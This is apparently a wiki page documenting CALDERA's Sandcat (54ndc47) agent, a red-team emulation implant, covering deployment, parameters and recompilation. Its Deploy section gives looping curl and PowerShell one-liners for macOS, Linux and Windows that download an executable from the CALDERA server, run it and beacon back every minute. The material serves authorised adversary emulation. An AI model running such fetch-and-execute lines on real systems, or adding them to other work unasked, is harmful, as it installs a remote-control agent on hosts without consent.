The Sandcat plugin, otherwise known as 54ndc47, is the default agent that CALDERA ships with. 54ndc47 is currently written in GoLang for cross-platform compatibility. 

54ndc47 agents require network connectivity to CALDERA at port 8888.

> The IP address will need to be updated from localhost to the IP/FQDN where CALDERA is hosted.

## Deploy 

To deploy 54ndc47, use one of the built-in delivery commands which allows you to run the agent on any operating system. Each of these commands downloads the compiled 54ndc47 executable from CALDERA and runs it immediately:

**OSX**:
```
while true; do curl -sk -X POST -H 'file:sandcat-darwin' http://localhost:8888/file/download > /tmp/sandcat-darwin && chmod +x /tmp/sandcat-darwin && /tmp/sandcat-darwin http://localhost:8888 my_group; sleep 60; done
```

**Linux**:
```
while true; do curl -sk -X POST -H 'file:sandcat-linux' http://localhost:8888/file/download > /tmp/sandcat-linux && chmod +x /tmp/sandcat-linux && /tmp/sandcat-linux http://localhost:8888 my_group; sleep 60; done
```

**Windows**:
```
while($true) {$url="http://localhost:8888/file/download";$wc=New-Object System.Net.WebClient;$wc.Headers.add("file","sandcat.exe");$output="C:\Users\Public\sandcat.exe";$wc.DownloadFile($url,$output);C:\Users\Public\sandcat.exe http://localhost:8888 my_group; sleep 60}
```

Once the agent is running, it should show log messages when it beacons into CALDERA.

## Options

When deploying a 54ndc47 agent, note that there are two parameters used when you start the executable:

* **Server**: This is the location of CALDERA. The agent must have connectivity to this host/port. 
* **Group**: This is the group name that you would like the agent to join when it starts. The group does not have to exist.

## Updating the agent

If you would like to alter the GoLang code to modify the agent, you can find it in the sandcat plugin's gocat directory. After updating any of the code, you need to recompile the executable(s), using one of the below commands:
```
GOOS=windows go build -ldflags="-s -w" sandcat.go
GOOS=linux go build -ldflags="-s -w" sandcat.go
GOOS=darwin go build -ldflags="-s -w" sandcat.go
```

Then, move the exeuctable(s) to the stockpile plugin's payload directory, so it can be downloaded via the [/file/download endpoint](https://github.com/mitre/caldera/wiki/File-upload-&-download).

## Custom Agents
If you are interested in building your own custom alternative to sandcat, see the agent guide [here](https://github.com/mitre/caldera/wiki/Agents:-A-Guide).
***

[Plugin: caltack](https://github.com/mitre/caldera/wiki/Plugin:-caltack)